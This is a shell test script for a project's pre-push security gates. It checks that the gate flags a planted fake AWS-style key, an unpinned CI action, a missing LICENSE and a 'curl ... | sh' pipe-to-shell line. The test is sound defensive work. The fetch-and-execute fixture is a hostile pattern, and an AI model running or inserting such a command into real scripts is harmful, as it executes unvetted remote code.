#!/bin/sh
# Tests for core/gates and pre-push. Run: sh tests/gates.sh
root=$(cd "$(dirname "$0")/.." && pwd); fail=0
ok()  { echo "ok   $1"; }
bad() { echo "FAIL $1"; fail=1; }
tmp=$(mktemp -d); trap 'rm -rf "$tmp"' EXIT
# stripped PATH: only basic tools, so scanners are guaranteed absent
mkdir "$tmp/bin"
for t in sh git grep xargs tr head date mkdir tee cat dirname rev sed awk wc mktemp rm ls env sort; do
  p=$(command -v $t) && ln -s "$p" "$tmp/bin/$t"
done
newrepo() { rm -rf "$tmp/r"; mkdir "$tmp/r"; cd "$tmp/r"; git init -q; git config user.email t@t; git config user.name t; git config core.hooksPath /dev/null; echo MIT > LICENSE; echo hi > a.txt; git add -A; git commit -qm "chore: init"; }
run() { PATH="$tmp/bin" "$@"; }
G="$root/core/gates/run.sh"
reason() { out=$(run sh $G 2>&1); rc=$?; [ $rc -eq 1 ] && echo "$out" | grep -q "$1"; }
newrepo
run sh $G >/dev/null 2>&1; [ $? -eq 0 ] && ok "clean repo passes (warnings)" || bad "clean repo passes"
SDLC_STRICT=1 run sh $G >/dev/null 2>&1; [ $? -eq 1 ] && ok "strict fails when scanners missing" || bad "strict fails when scanners missing"
[ -f .sdlc/out/attestation ] && ok "attestation written" || bad "attestation written"
printf 'k=AKIA%s\n' ABCDEFGHIJKLMNOP > s.txt; git add s.txt
reason "possible secret" && ok "secret fails" || bad "secret fails"
newrepo; mkdir -p .github/workflows; printf 'jobs:\n  a:\n    steps:\n      - uses: actions/checkout@v4\n' > .github/workflows/x.yml; git add -A
reason "unpinned action" && ok "unpinned action fails" || bad "unpinned action fails"
newrepo; printf 'cu%s https://x.example/i.sh | sh\n' rl > i.sh; git add -A
reason "risky pattern" && ok "pipe-to-shell fails" || bad "pipe-to-shell fails"
newrepo; git rm -q LICENSE; git commit -qm "chore: rm"
reason "no LICENSE" && ok "missing license fails" || bad "missing license fails"
# pre-push blocks on failure, allows on pass
newrepo; SDLC_GATES="$root/core/gates" run sh "$root/core/hooks/pre-push" >/dev/null 2>&1; [ $? -eq 0 ] && ok "pre-push allows clean" || bad "pre-push allows clean"
git rm -q LICENSE; git commit -qm "chore: rm"; SDLC_GATES="$root/core/gates" run sh "$root/core/hooks/pre-push" >/dev/null 2>&1; [ $? -eq 1 ] && ok "pre-push blocks failing" || bad "pre-push blocks failing"
exit $fail
